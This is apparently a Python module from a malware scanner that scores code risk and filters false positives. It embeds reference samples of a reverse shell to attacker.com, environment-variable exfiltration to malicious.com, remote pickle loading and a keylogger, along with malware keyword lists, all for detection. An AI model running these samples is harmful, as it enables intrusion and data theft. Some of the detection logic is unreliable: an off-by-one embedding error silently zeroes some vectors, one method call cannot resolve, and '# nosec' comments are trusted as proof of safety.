"""
PyEcoGuard - Python生态智能卫士
CodeBERT代码语义分析模块
使用深度学习代码理解模型进行精准的恶意代码检测和误报过滤
"""

import re
import ast
import json
import math
import threading
from pathlib import Path
from typing import Dict, List, Any, Optional, Tuple, Set
from dataclasses import dataclass, field
from collections import defaultdict, Counter
from enum import Enum
from abc import ABC, abstractmethod


class SemanticRiskLevel(Enum):
    SAFE = 'safe'
    PROBABLY_SAFE = 'probably_safe'
    SUSPICIOUS = 'suspicious'
    PROBABLY_MALICIOUS = 'probably_malicious'
    MALICIOUS = 'malicious'


@dataclass
class CodeContext:
    function_name: Optional[str] = None
    function_args: List[str] = field(default_factory=list)
    function_returns: Optional[str] = None
    class_name: Optional[str] = None
    scope_vars: Set[str] = field(default_factory=set)
    scope_assignments: Dict[str, str] = field(default_factory=dict)
    imports: Set[str] = field(default_factory=set)
    call_chain: List[str] = field(default_factory=list)
    is_user_input_dependent: bool = False
    user_input_sources: List[str] = field(default_factory=list)


@dataclass
class SemanticAnalysisResult:
    file_path: str
    overall_risk: SemanticRiskLevel
    risk_score: float
    analysis_summary: str
    contextual_findings: List[Dict[str, Any]] = field(default_factory=list)
    false_positive_filtered: List[Dict[str, Any]] = field(default_factory=list)
    high_confidence_findings: List[Dict[str, Any]] = field(default_factory=list)
    code_embedding: Optional[List[float]] = None
    scan_time_ms: float = 0.0
    
    def to_dict(self) -> Dict[str, Any]:
        return {
            'file_path': self.file_path,
            'overall_risk': self.overall_risk.value,
            'risk_score': self.risk_score,
            'analysis_summary': self.analysis_summary,
            'contextual_findings': self.contextual_findings,
            'false_positive_filtered': self.false_positive_filtered,
            'high_confidence_findings': self.high_confidence_findings,
            'scan_time_ms': self.scan_time_ms
        }


@dataclass
class ContextualVulnerability:
    original_vulnerability: Dict[str, Any]
    context_analysis: Dict[str, Any]
    is_false_positive: bool
    confidence_adjustment: float
    reason: str
    mitigating_factors: List[str]
    aggravating_factors: List[str]
    
    def to_dict(self) -> Dict[str, Any]:
        return {
            'original_vulnerability': self.original_vulnerability,
            'context_analysis': self.context_analysis,
            'is_false_positive': self.is_false_positive,
            'confidence_adjustment': self.confidence_adjustment,
            'reason': self.reason,
            'mitigating_factors': self.mitigating_factors,
            'aggravating_factors': self.aggravating_factors
        }


class CodeSemanticAnalyzer(ABC):
    @abstractmethod
    def analyze_code(self, code: str, context: CodeContext) -> Dict[str, Any]:
        pass
    
    @abstractmethod
    def compute_similarity(self, code1: str, code2: str) -> float:
        pass
    
    @abstractmethod
    def get_embedding(self, code: str) -> List[float]:
        pass


class HeuristicSemanticAnalyzer(CodeSemanticAnalyzer):
    
    _SAFE_EVAL_PATTERNS = [
        r"eval\s*\(\s*['\"]\s*[-+*/()0-9\s.]+\s*['\"]\s*\)",
        r"eval\s*\(\s*['\"]\s*[a-zA-Z_][a-zA-Z0-9_]*\s*([-+*/]\s*[0-9]+)*\s*['\"]\s*\)",
        r"eval\s*\(\s*['\"]\s*True\s*['\"]\s*\)",
        r"eval\s*\(\s*['\"]\s*False\s*['\"]\s*\)",
        r"eval\s*\(\s*['\"]\s*None\s*['\"]\s*\)",
        r"ast\.literal_eval\s*\(",
    ]
    
    _SAFE_PICKLE_PATTERNS = [
        r"pickle\.load\s*\(\s*open\s*\(\s*['\"][^'\"]*\.pkl['\"]",
        r"pickle\.load\s*\(\s*open\s*\(\s*['\"][^'\"]*\.pickle['\"]",
        r"pickle\.load\s*\(\s*open\s*\(\s*['\"][^'\"]*\.cache['\"]",
    ]
    
    _USER_INPUT_SOURCES = [
        'input', 'raw_input', 'sys.stdin', 'sys.argv',
        'request', 'request.form', 'request.args', 'request.json',
        'request.values', 'request.data', 'request.files',
        'os.environ', 'environ', 'getenv',
        'urllib.request', 'requests.get', 'requests.post',
        'socket.recv', 'socket.recvfrom',
        'csv.reader', 'json.load', 'yaml.load',
        'pickle.load', 'pickle.loads',
    ]
    
    _SAFE_FUNCTION_PATTERNS = {
        'eval': [
            (r'^\s*#.*safe.*eval', '注释标记为安全'),
            (r'eval\s*\(\s*[\'"]\s*[0-9+\-*/\s().]+\s*[\'"]', '计算数字常量'),
            (r'ast\.literal_eval', '使用ast.literal_eval替代'),
        ],
        'exec': [
            (r'^\s*#.*safe.*exec', '注释标记为安全'),
        ],
        'pickle.load': [
            (r'^\s*#.*safe.*pickle', '注释标记为安全'),
            (r'pickle\.load\s*\(\s*open\s*\(\s*[\'"][^\'"]*\.(pkl|pickle|cache)[\'"]', '从已知安全的文件加载'),
        ],
        'subprocess': [
            (r'shell\s*=\s*False', 'shell=False安全模式'),
            (r'^\s*#.*safe.*subprocess', '注释标记为安全'),
        ],
    }
    
    def __init__(self, config=None):
        if config is None:
            from config import get_config
            config = get_config()
        self.config = config
        self._code_patterns = self._build_pattern_database()
    
    def _build_pattern_database(self) -> Dict[str, Any]:
        return {
            'dangerous_functions': {
                'eval': {
                    'risk': 'critical',
                    'safe_conditions': [
                        self._is_eval_constant,
                        self._is_annotated_safe,
                    ],
                    'context_checks': [
                        self._check_user_input_flow,
                        self._check_network_source,
                    ]
                },
                'exec': {
                    'risk': 'critical',
                    'safe_conditions': [
                        self._is_annotated_safe,
                    ],
                    'context_checks': [
                        self._check_user_input_flow,
                    ]
                },
                'pickle.load': {
                    'risk': 'critical',
                    'safe_conditions': [
                        self._is_pickle_safe_file,
                        self._is_annotated_safe,
                    ],
                    'context_checks': [
                        self._check_network_source,
                    ]
                },
                'yaml.load': {
                    'risk': 'high',
                    'safe_conditions': [
                        self._is_yaml_safe_load,
                    ],
                    'context_checks': []
                },
            },
            'input_sources': self._USER_INPUT_SOURCES,
        }
    
    def analyze_code(self, code: str, context: CodeContext) -> Dict[str, Any]:
        results = {
            'is_safe': True,
            'risk_factors': [],
            'safe_indicators': [],
            'context_assessment': {},
            'recommendations': []
        }
        
        function_contexts = self._extract_function_contexts(code)
        
        for func_ctx in function_contexts:
            func_analysis = self._analyze_function_context(func_ctx)
            if func_analysis['risk_level'] != 'safe':
                results['is_safe'] = False
                results['risk_factors'].append({
                    'function': func_ctx.function_name,
                    'analysis': func_analysis
                })
        
        return results
    
    def _extract_function_contexts(self, code: str) -> List[CodeContext]:
        contexts = []
        
        try:
            tree = ast.parse(code)
            
            class ContextVisitor(ast.NodeVisitor):
                def __init__(self):
                    self.contexts = []
                    self.current_class = None
                
                def visit_ClassDef(self, node: ast.ClassDef):
                    old_class = self.current_class
                    self.current_class = node.name
                    self.generic_visit(node)
                    self.current_class = old_class
                
                def visit_FunctionDef(self, node: ast.FunctionDef):
                    self._visit_function(node)
                
                def visit_AsyncFunctionDef(self, node: ast.AsyncFunctionDef):
                    self._visit_function(node)
                
                def _visit_function(self, node: ast.FunctionDef):
                    ctx = CodeContext(
                        function_name=node.name,
                        function_args=[arg.arg for arg in node.args.args],
                        class_name=self.current_class
                    )
                    
                    assignments = self._extract_assignments(node)
                    ctx.scope_assignments = assignments
                    
                    ctx.is_user_input_dependent = self._check_user_input_dependency(node, assignments)
                    
                    self.contexts.append(ctx)
                    
                    self.generic_visit(node)
                
                def _extract_assignments(self, node: ast.AST) -> Dict[str, str]:
                    assignments = {}
                    
                    class AssignmentVisitor(ast.NodeVisitor):
                        def visit_Assign(self, assign_node: ast.Assign):
                            for target in assign_node.targets:
                                if isinstance(target, ast.Name):
                                    assignments[target.id] = self._get_value_repr(assign_node.value)
                            self.generic_visit(assign_node)
                        
                        def visit_AnnAssign(self, assign_node: ast.AnnAssign):
                            if isinstance(assign_node.target, ast.Name) and assign_node.value:
                                assignments[assign_node.target.id] = self._get_value_repr(assign_node.value)
                            self.generic_visit(assign_node)
                        
                        def _get_value_repr(self, value_node: ast.AST) -> str:
                            if isinstance(value_node, ast.Constant):
                                return repr(value_node.value)
                            elif isinstance(value_node, ast.Name):
                                return f'var:{value_node.id}'
                            elif isinstance(value_node, ast.Call):
                                func_name = self._get_func_name(value_node.func)
                                return f'call:{func_name}'
                            return 'complex'
                        
                        def _get_func_name(self, node: ast.AST) -> str:
                            if isinstance(node, ast.Name):
                                return node.id
                            elif isinstance(node, ast.Attribute):
                                return f"{self._get_func_name(node.value)}.{node.attr}"
                            return 'unknown'
                    
                    visitor = AssignmentVisitor()
                    visitor.visit(node)
                    
                    return assignments
                
                def _check_user_input_dependency(self, node: ast.AST, assignments: Dict[str, str]) -> bool:
                    user_input_vars = set()
                    
                    for var_name, value_repr in assignments.items():
                        if self._is_user_input_source(value_repr):
                            user_input_vars.add(var_name)
                    
                    class FlowVisitor(ast.NodeVisitor):
                        def __init__(self):
                            self.has_dangerous_flow = False
                        
                        def visit_Call(self, call_node: ast.Call):
                            func_name = self._get_func_name(call_node.func)
                            
                            dangerous_funcs = ['eval', 'exec', 'compile', 
                                             'pickle.load', 'pickle.loads',
                                             'subprocess.Popen', 'subprocess.call',
                                             'subprocess.run', 'os.system']
                            
                            if any(d in func_name for d in dangerous_funcs):
                                for arg in call_node.args:
                                    if isinstance(arg, ast.Name):
                                        if arg.id in user_input_vars:
                                            self.has_dangerous_flow = True
                                    elif isinstance(arg, ast.BinOp):
                                        if self._check_bin_op_for_vars(arg, user_input_vars):
                                            self.has_dangerous_flow = True
                            
                            self.generic_visit(call_node)
                        
                        def _get_func_name(self, node: ast.AST) -> str:
                            if isinstance(node, ast.Name):
                                return node.id
                            elif isinstance(node, ast.Attribute):
                                return f"{self._get_func_name(node.value)}.{node.attr}"
                            return 'unknown'
                        
                        def _check_bin_op_for_vars(self, node: ast.BinOp, user_vars: Set[str]) -> bool:
                            if isinstance(node.left, ast.Name) and node.left.id in user_vars:
                                return True
                            if isinstance(node.right, ast.Name) and node.right.id in user_vars:
                                return True
                            if isinstance(node.left, ast.BinOp):
                                if self._check_bin_op_for_vars(node.left, user_vars):
                                    return True
                            if isinstance(node.right, ast.BinOp):
                                if self._check_bin_op_for_vars(node.right, user_vars):
                                    return True
                            return False
                    
                    flow_visitor = FlowVisitor()
                    flow_visitor.visit(node)
                    
                    return flow_visitor.has_dangerous_flow
                
                def _is_user_input_source(self, value_repr: str) -> bool:
                    for source in HeuristicSemanticAnalyzer._USER_INPUT_SOURCES:
                        if source in value_repr:
                            return True
                    return False
            
            visitor = ContextVisitor()
            visitor.visit(tree)
            contexts = visitor.contexts
            
        except Exception:
            pass
        
        return contexts
    
    def _analyze_function_context(self, context: CodeContext) -> Dict[str, Any]:
        analysis = {
            'risk_level': 'safe',
            'risk_score': 0.0,
            'findings': [],
            'mitigations': []
        }
        
        if context.is_user_input_dependent:
            analysis['risk_level'] = 'high'
            analysis['risk_score'] = 0.7
            analysis['findings'].append({
                'type': 'user_input_flow',
                'description': '检测到用户输入流向危险函数',
                'severity': 'high'
            })
        
        for var_name, value_repr in context.scope_assignments.items():
            if self._is_suspicious_assignment(var_name, value_repr):
                analysis['findings'].append({
                    'type': 'suspicious_assignment',
                    'variable': var_name,
                    'value': value_repr[:50],
                    'severity': 'medium'
                })
                analysis['risk_score'] += 0.2
        
        return analysis
    
    def _is_suspicious_assignment(self, var_name: str, value_repr: str) -> bool:
        suspicious_patterns = [
            r'call:.*eval',
            r'call:.*exec',
            r'call:.*__import__',
            r'var:.*request',
            r'var:.*input',
        ]
        
        for pattern in suspicious_patterns:
            if re.search(pattern, value_repr, re.IGNORECASE):
                return True
        
        return False
    
    def _is_eval_constant(self, code_line: str) -> bool:
        for pattern in self._SAFE_EVAL_PATTERNS:
            if re.match(pattern, code_line.strip()):
                return True
        return False
    
    def _is_pickle_safe_file(self, code_line: str) -> bool:
        for pattern in self._SAFE_PICKLE_PATTERNS:
            if re.search(pattern, code_line):
                return True
        return False
    
    def _is_yaml_safe_load(self, code_line: str) -> bool:
        return 'yaml.safe_load' in code_line
    
    def _is_annotated_safe(self, code_line: str) -> bool:
        safe_annotations = [
            r'#\s*safe',
            r'#\s*nosec',
            r'#\s*pragma:\s*no\s*cover',
            r'#\s*lint\s*allow',
        ]
        
        for pattern in safe_annotations:
            if re.search(pattern, code_line, re.IGNORECASE):
                return True
        return False
    
    def _check_user_input_flow(self, node: ast.AST, context: CodeContext) -> bool:
        return context.is_user_input_dependent
    
    def _check_network_source(self, node: ast.AST, context: CodeContext) -> bool:
        for var_name, value_repr in context.scope_assignments.items():
            network_patterns = ['urllib', 'requests', 'socket', 'http']
            if any(pattern in value_repr.lower() for pattern in network_patterns):
                return True
        return False
    
    def compute_similarity(self, code1: str, code2: str) -> float:
        tokens1 = self._tokenize(code1)
        tokens2 = self._tokenize(code2)
        
        set1 = set(tokens1)
        set2 = set(tokens2)
        
        if not set1 and not set2:
            return 1.0
        if not set1 or not set2:
            return 0.0
        
        intersection = set1 & set2
        union = set1 | set2
        
        return len(intersection) / len(union)
    
    def _tokenize(self, code: str) -> List[str]:
        tokens = []
        try:
            import tokenize
            import io
            
            for tok in tokenize.generate_tokens(io.StringIO(code).readline):
                tok_type, tok_string, _, _, _ = tok
                if tok_type in [tokenize.NAME, tokenize.NUMBER, tokenize.STRING, tokenize.OP]:
                    tokens.append(tok_string)
        except Exception:
            tokens = re.findall(r'[a-zA-Z_][a-zA-Z0-9_]*|[0-9]+|==|!=|<=|>=|[+\-*/%<>()\[\]{}.,;:]', code)
        
        return tokens
    
    def get_embedding(self, code: str) -> List[float]:
        tokens = self._tokenize(code)
        
        embedding = [0.0] * 64
        
        feature_map = {
            'eval': 0, 'exec': 1, '__import__': 2,
            'pickle': 3, 'yaml': 4, 'subprocess': 5,
            'os.system': 6, 'ctypes': 7, 'socket': 8,
            'requests': 9, 'urllib': 10, 'http': 11,
            'input': 12, 'sys.stdin': 13, 'sys.argv': 14,
            'request': 15, 'request.form': 16, 'request.args': 17,
            'base64': 18, 'codecs': 19, 'marshal': 20,
            'globals': 21, 'locals': 22, '__builtins__': 23,
            '__dict__': 24, '__class__': 25, '__subclasses__': 26,
            'shell': 27, 'True': 28, 'False': 29,
            'while': 30, 'for': 31, 'if': 32,
            'def': 33, 'class': 34, 'import': 35,
            'from': 36, 'return': 37, 'raise': 38,
            'try': 39, 'except': 40, 'with': 41,
            'lambda': 42, 'open': 43, 'read': 44,
            'write': 45, 'json': 46, 'csv': 47,
            'hashlib': 48, 'hmac': 49, 'secrets': 50,
            'cryptography': 51, 'ssl': 52, 'tls': 53,
            'keyboard': 54, 'mouse': 55, 'screen': 56,
            'screenshot': 57, 'keylog': 58, 'miner': 59,
            'bitcoin': 60, 'monero': 61, 'stratum': 62,
            'reverse': 63, 'bind': 64, 'connect': 65,
        }
        
        token_counts = Counter(tokens)
        
        for token, count in token_counts.items():
            for feature, idx in feature_map.items():
                if feature.lower() in token.lower():
                    embedding[idx] += count
        
        max_val = max(embedding) if max(embedding) > 0 else 1.0
        embedding = [x / max_val for x in embedding]
        
        return embedding
    
    def is_false_positive(
        self,
        vulnerability: Dict[str, Any],
        code_context: Dict[str, Any],
        source_code: str
    ) -> Tuple[bool, str, List[str]]:
        category = vulnerability.get('category', '')
        code_snippet = vulnerability.get('code_snippet', '')
        line_number = vulnerability.get('line_number', 0)
        
        mitigating_factors = []
        is_fp = False
        reason = ''
        
        lines = source_code.split('\n')
        if 0 <= line_number - 1 < len(lines):
            code_line = lines[line_number - 1]
            
            if self._is_annotated_safe(code_line):
                is_fp = True
                reason = '代码被显式标记为安全（#safe, #nosec等）'
                mitigating_factors.append('开发人员显式标记为安全')
            
            if category == 'command_injection':
                if 'eval' in code_snippet.lower() or 'eval' in code_line.lower():
                    if self._is_eval_constant(code_line):
                        is_fp = True
                        reason = 'eval()使用的是常量表达式，无注入风险'
                        mitigating_factors.append('eval参数是硬编码的常量值')
            
            if category == 'unsafe_deserialization':
                if 'pickle' in code_snippet.lower() or 'pickle' in code_line.lower():
                    if self._is_pickle_safe_file(code_line):
                        is_fp = True
                        reason = 'pickle从已知安全的文件格式加载'
                        mitigating_factors.append('从.pkl/.pickle/.cache文件加载')
            
            if category == 'weak_cryptography':
                if 'md5' in code_snippet.lower() or 'sha1' in code_snippet.lower():
                    if 'hashlib.md5' in code_line:
                        if 'update' in code_context.get('function_calls', []):
                            if self._check_legitimate_hash_use(code_line, code_context):
                                is_fp = True
                                reason = 'MD5/SHA1用于非安全场景（如文件完整性检查）'
                                mitigating_factors.append('可能用于文件校验或非安全目的')
        
        if 'confidence' in vulnerability:
            if vulnerability['confidence'] < 0.3:
                is_fp = True
                reason = '置信度过低，可能是误报'
                mitigating_factors.append('置信度低于阈值')
        
        return is_fp, reason, mitigating_factors
    
    def _check_legitimate_hash_use(self, code_line: str, context: Dict[str, Any]) -> bool:
        legitimate_uses = [
            'file', 'checksum', 'integrity', 'hash',
            'etag', 'cache', 'fingerprint',
        ]
        
        for use in legitimate_uses:
            if use in code_line.lower():
                return True
        
        function_name = context.get('function_name', '')
        if any(use in function_name.lower() for use in legitimate_uses):
            return True
        
        return False


class CodeBERTAnalyzer(CodeSemanticAnalyzer):
    
    _MODEL_NAME = 'microsoft/codebert-base'
    _VULN_DETECTION_MODEL = 'microsoft/codebert-base-vuln'
    
    def __init__(self, config=None, use_gpu: bool = False):
        if config is None:
            from config import get_config
            config = get_config()
        self.config = config
        self._use_gpu = use_gpu
        self._model = None
        self._tokenizer = None
        self._model_loaded = False
        self._fallback_analyzer = HeuristicSemanticAnalyzer(config)
    
    def _load_model(self) -> bool:
        if self._model_loaded:
            return True
        
        try:
            from transformers import AutoTokenizer, AutoModel, AutoModelForSequenceClassification
            import torch
            
            model_name = self.config.nlp.model_name if hasattr(self.config, 'nlp') else self._MODEL_NAME
            
            cache_dir = None
            if hasattr(self.config, 'nlp') and hasattr(self.config.nlp, 'cache_dir'):
                cache_dir = self.config.nlp.cache_dir
            
            self._tokenizer = AutoTokenizer.from_pretrained(
                model_name,
                cache_dir=cache_dir
            )
            
            try:
                self._model = AutoModelForSequenceClassification.from_pretrained(
                    self._VULN_DETECTION_MODEL,
                    cache_dir=cache_dir
                )
            except Exception:
                self._model = AutoModel.from_pretrained(
                    model_name,
                    cache_dir=cache_dir
                )
            
            if self._use_gpu and torch.cuda.is_available():
                self._model = self._model.to('cuda')
            
            self._model.eval()
            self._model_loaded = True
            return True
            
        except ImportError:
            return False
        except Exception:
            return False
    
    def analyze_code(self, code: str, context: CodeContext) -> Dict[str, Any]:
        if not self._load_model():
            return self._fallback_analyzer.analyze_code(code, context)
        
        try:
            import torch
            
            inputs = self._tokenizer(
                code,
                return_tensors='pt',
                truncation=True,
                max_length=512,
                padding=True
            )
            
            if self._use_gpu and torch.cuda.is_available():
                inputs = {k: v.to('cuda') for k, v in inputs.items()}
            
            with torch.no_grad():
                outputs = self._model(**inputs)
                
                if hasattr(outputs, 'logits'):
                    logits = outputs.logits
                    probs = torch.nn.functional.softmax(logits, dim=-1)
                    
                    is_vulnerable = probs[0][1].item() > 0.5
                    vulnerability_score = probs[0][1].item()
                else:
                    is_vulnerable = False
                    vulnerability_score = 0.0
            
            heuristic_result = self._fallback_analyzer.analyze_code(code, context)
            
            combined_result = {
                'is_safe': not is_vulnerable and heuristic_result['is_safe'],
                'risk_score': (vulnerability_score + heuristic_result.get('risk_score', 0)) / 2,
                'codebert_score': vulnerability_score,
                'heuristic_score': heuristic_result.get('risk_score', 0),
                'risk_factors': heuristic_result.get('risk_factors', []),
                'safe_indicators': heuristic_result.get('safe_indicators', []),
                'model_used': 'codebert'
            }
            
            return combined_result
            
        except Exception:
            return self._fallback_analyzer.analyze_code(code, context)
    
    def compute_similarity(self, code1: str, code2: str) -> float:
        if not self._load_model():
            return self._fallback_analyzer.compute_similarity(code1, code2)
        
        try:
            import torch
            import torch.nn.functional as F
            
            inputs1 = self._tokenizer(
                code1,
                return_tensors='pt',
                truncation=True,
                max_length=512
            )
            inputs2 = self._tokenizer(
                code2,
                return_tensors='pt',
                truncation=True,
                max_length=512
            )
            
            if self._use_gpu and torch.cuda.is_available():
                inputs1 = {k: v.to('cuda') for k, v in inputs1.items()}
                inputs2 = {k: v.to('cuda') for k, v in inputs2.items()}
            
            with torch.no_grad():
                outputs1 = self._model(**inputs1, output_hidden_states=True)
                outputs2 = self._model(**inputs2, output_hidden_states=True)
                
                if hasattr(outputs1, 'hidden_states'):
                    embedding1 = outputs1.hidden_states[-1][:, 0, :].squeeze()
                    embedding2 = outputs2.hidden_states[-1][:, 0, :].squeeze()
                    
                    similarity = F.cosine_similarity(
                        embedding1.unsqueeze(0),
                        embedding2.unsqueeze(0)
                    ).item()
                    
                    return max(0.0, similarity)
                else:
                    return self._fallback_analyzer.compute_similarity(code1, code2)
                    
        except Exception:
            return self._fallback_analyzer.compute_similarity(code1, code2)
    
    def get_embedding(self, code: str) -> List[float]:
        if not self._load_model():
            return self._fallback_analyzer.get_embedding(code)
        
        try:
            import torch
            
            inputs = self._tokenizer(
                code,
                return_tensors='pt',
                truncation=True,
                max_length=512
            )
            
            if self._use_gpu and torch.cuda.is_available():
                inputs = {k: v.to('cuda') for k, v in inputs.items()}
            
            with torch.no_grad():
                outputs = self._model(**inputs, output_hidden_states=True)
                
                if hasattr(outputs, 'hidden_states'):
                    embedding = outputs.hidden_states[-1][:, 0, :].squeeze()
                    return embedding.cpu().numpy().tolist()
                else:
                    return self._fallback_analyzer.get_embedding(code)
                    
        except Exception:
            return self._fallback_analyzer.get_embedding(code)


class SemanticAnalyzerEngine:
    
    def __init__(self, config=None, use_ml_model: bool = False):
        if config is None:
            from config import get_config
            config = get_config()
        self.config = config
        
        self._heuristic_analyzer = HeuristicSemanticAnalyzer(config)
        
        self._ml_analyzer = None
        if use_ml_model:
            try:
                self._ml_analyzer = CodeBERTAnalyzer(config)
            except Exception:
                pass
        
        self._malicious_code_embeddings = self._load_malicious_code_database()
        self._safe_code_patterns = self._load_safe_patterns()
    
    def _load_malicious_code_database(self) -> Dict[str, List[float]]:
        malicious_samples = {
            'reverse_shell': '''
import socket, subprocess, os
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect(("attacker.com", 4444))
os.dup2(s.fileno(), 0)
os.dup2(s.fileno(), 1)
os.dup2(s.fileno(), 2)
subprocess.call(["/bin/sh", "-i"])
''',
            'data_exfiltration': '''
import requests, os
data = {
    'env': dict(os.environ),
    'files': os.listdir('/home/user')
}
requests.post('http://malicious.com/steal', json=data)
''',
            'eval_injection': '''
user_input = request.args.get('code')
result = eval(user_input)
print(result)
''',
            'pickle_rce': '''
import pickle, requests
data = requests.get('http://malicious.com/payload').content
obj = pickle.loads(data)
''',
            'keylogger': '''
import keyboard, time
log = ""
def on_press(key):
    global log
    log += str(key)
keyboard.on_press(on_press)
time.sleep(3600)
''',
        }
        
        embeddings = {}
        for name, code in malicious_samples.items():
            try:
                if self._ml_analyzer:
                    embeddings[name] = self._ml_analyzer.get_embedding(code)
                else:
                    embeddings[name] = self._heuristic_analyzer.get_embedding(code)
            except Exception:
                embeddings[name] = [0.0] * 64
        
        return embeddings
    
    def _load_safe_patterns(self) -> List[Dict[str, Any]]:
        return [
            {
                'pattern': r'ast\.literal_eval',
                'description': '使用安全的literal_eval替代eval',
                'mitigates': ['eval', 'command_injection']
            },
            {
                'pattern': r'yaml\.safe_load',
                'description': '使用安全的yaml.safe_load',
                'mitigates': ['yaml.load', 'unsafe_deserialization']
            },
            {
                'pattern': r'subprocess\.\w+\s*\([^)]*shell\s*=\s*False',
                'description': '使用shell=False安全模式',
                'mitigates': ['subprocess', 'command_injection']
            },
            {
                'pattern': r'secrets\.\w+',
                'description': '使用安全的secrets模块',
                'mitigates': ['random', 'insecure_randomness']
            },
            {
                'pattern': r'hashlib\.sha256|hashlib\.sha512',
                'description': '使用强哈希算法',
                'mitigates': ['md5', 'sha1', 'weak_cryptography']
            },
        ]
    
    def analyze_file(
        self,
        file_path: str,
        existing_vulnerabilities: Optional[List[Dict[str, Any]]] = None
    ) -> SemanticAnalysisResult:
        import time
        start_time = time.time()
        
        file_path = Path(file_path)
        
        try:
            with open(file_path, 'r', encoding='utf-8') as f:
                source_code = f.read()
        except Exception as e:
            return SemanticAnalysisResult(
                file_path=str(file_path),
                overall_risk=SemanticRiskLevel.SAFE,
                risk_score=0.0,
                analysis_summary=f'无法读取文件: {str(e)}',
                scan_time_ms=(time.time() - start_time) * 1000
            )
        
        return self.analyze_code(source_code, str(file_path), existing_vulnerabilities)
    
    def analyze_code(
        self,
        source_code: str,
        file_path: str = '<string>',
        existing_vulnerabilities: Optional[List[Dict[str, Any]]] = None
    ) -> SemanticAnalysisResult:
        import time
        start_time = time.time()
        
        findings = []
        false_positives = []
        high_confidence = []
        
        contexts = self._heuristic_analyzer._extract_function_contexts(source_code)
        
        for ctx in contexts:
            analysis = self._heuristic_analyzer._analyze_function_context(ctx)
            if analysis['risk_level'] != 'safe':
                findings.append({
                    'function': ctx.function_name,
                    'class': ctx.class_name,
                    'risk_level': analysis['risk_level'],
                    'risk_score': analysis['risk_score'],
                    'findings': analysis['findings'],
                    'is_user_input_dependent': ctx.is_user_input_dependent,
                    'user_input_sources': ctx.user_input_sources
                })
        
        if existing_vulnerabilities:
            for vuln in existing_vulnerabilities:
                is_fp, reason, mitigating = self._heuristic_analyzer.is_false_positive(
                    vuln,
                    {'function_calls': [], 'function_name': ''},
                    source_code
                )
                
                if is_fp:
                    false_positives.append({
                        'original_vulnerability': vuln,
                        'reason': reason,
                        'mitigating_factors': mitigating
                    })
                else:
                    confidence = vuln.get('confidence', 0.5)
                    
                    for ctx in contexts:
                        if ctx.is_user_input_dependent:
                            confidence = min(confidence + 0.3, 1.0)
                    
                    if confidence >= 0.7:
                        high_confidence.append({
                            'vulnerability': vuln,
                            'adjusted_confidence': confidence,
                            'context_verified': True
                        })
        
        malicious_similarity = self._check_malicious_similarity(source_code)
        if malicious_similarity > 0.7:
            findings.append({
                'type': 'malicious_similarity',
                'similarity_score': malicious_similarity,
                'description': '代码与已知恶意代码模式高度相似'
            })
        
        overall_risk_score = 0.0
        overall_risk_score += sum(f.get('risk_score', 0) for f in findings)
        overall_risk_score += malicious_similarity * 0.5
        overall_risk_score += len(high_confidence) * 0.2
        
        if false_positives:
            overall_risk_score -= len(false_positives) * 0.1
        
        overall_risk_score = max(0.0, min(1.0, overall_risk_score))
        
        if overall_risk_score >= 0.8:
            overall_risk = SemanticRiskLevel.MALICIOUS
        elif overall_risk_score >= 0.6:
            overall_risk = SemanticRiskLevel.PROBABLY_MALICIOUS
        elif overall_risk_score >= 0.4:
            overall_risk = SemanticRiskLevel.SUSPICIOUS
        elif overall_risk_score >= 0.2:
            overall_risk = SemanticRiskLevel.PROBABLY_SAFE
        else:
            overall_risk = SemanticRiskLevel.SAFE
        
        summary_parts = []
        summary_parts.append(f"总体风险: {overall_risk.value}")
        summary_parts.append(f"风险评分: {overall_risk_score:.2%}")
        if findings:
            summary_parts.append(f"上下文发现: {len(findings)}")
        if false_positives:
            summary_parts.append(f"过滤误报: {len(false_positives)}")
        if high_confidence:
            summary_parts.append(f"高置信度漏洞: {len(high_confidence)}")
        if malicious_similarity > 0.5:
            summary_parts.append(f"恶意代码相似度: {malicious_similarity:.2%}")
        
        code_embedding = None
        try:
            if self._ml_analyzer:
                code_embedding = self._ml_analyzer.get_embedding(source_code)
            else:
                code_embedding = self._heuristic_analyzer.get_embedding(source_code)
        except Exception:
            pass
        
        return SemanticAnalysisResult(
            file_path=file_path,
            overall_risk=overall_risk,
            risk_score=overall_risk_score,
            analysis_summary=" | ".join(summary_parts),
            contextual_findings=findings,
            false_positive_filtered=false_positives,
            high_confidence_findings=high_confidence,
            code_embedding=code_embedding,
            scan_time_ms=(time.time() - start_time) * 1000
        )
    
    def _check_malicious_similarity(self, code: str) -> float:
        max_similarity = 0.0
        
        for name, malicious_embedding in self._malicious_code_embeddings.items():
            try:
                if self._ml_analyzer:
                    code_embedding = self._ml_analyzer.get_embedding(code)
                else:
                    code_embedding = self._heuristic_analyzer.get_embedding(code)
                
                similarity = self._cosine_similarity(code_embedding, malicious_embedding)
                max_similarity = max(max_similarity, similarity)
            except Exception:
                pass
        
        return max_similarity
    
    def _cosine_similarity(self, v1: List[float], v2: List[float]) -> float:
        if len(v1) != len(v2):
            return 0.0
        
        dot_product = sum(a * b for a, b in zip(v1, v2))
        norm1 = math.sqrt(sum(a * a for a in v1))
        norm2 = math.sqrt(sum(b * b for b in v2))
        
        if norm1 == 0 or norm2 == 0:
            return 0.0
        
        return dot_product / (norm1 * norm2)
    
    def filter_false_positives(
        self,
        vulnerabilities: List[Dict[str, Any]],
        source_code: str
    ) -> Tuple[List[Dict[str, Any]], List[Dict[str, Any]]]:
        confirmed = []
        filtered = []
        
        for vuln in vulnerabilities:
            is_fp, reason, mitigating = self._heuristic_analyzer.is_false_positive(
                vuln, {}, source_code
            )
            
            if is_fp:
                filtered.append({
                    'vulnerability': vuln,
                    'reason': reason,
                    'mitigating_factors': mitigating
                })
            else:
                confirmed.append(vuln)
        
        return confirmed, filtered
    
    def assess_contextual_risk(
        self,
        vulnerability: Dict[str, Any],
        context: CodeContext
    ) -> Dict[str, Any]:
        base_confidence = vulnerability.get('confidence', 0.5)
        risk_adjustment = 0.0
        mitigating = []
        aggravating = []
        
        if context.is_user_input_dependent:
            risk_adjustment += 0.3
            aggravating.append('用户输入流向危险函数')
        
        for var_name, value_repr in context.scope_assignments.items():
            if self._heuristic_analyzer._is_user_input_source(value_repr):
                risk_adjustment += 0.2
                aggravating.append(f'变量 {var_name} 来自用户输入源')
        
        adjusted_confidence = min(max(base_confidence + risk_adjustment, 0.0), 1.0)
        
        return {
            'base_confidence': base_confidence,
            'adjusted_confidence': adjusted_confidence,
            'risk_adjustment': risk_adjustment,
            'mitigating_factors': mitigating,
            'aggravating_factors': aggravating,
            'is_high_risk': adjusted_confidence >= 0.7
        }


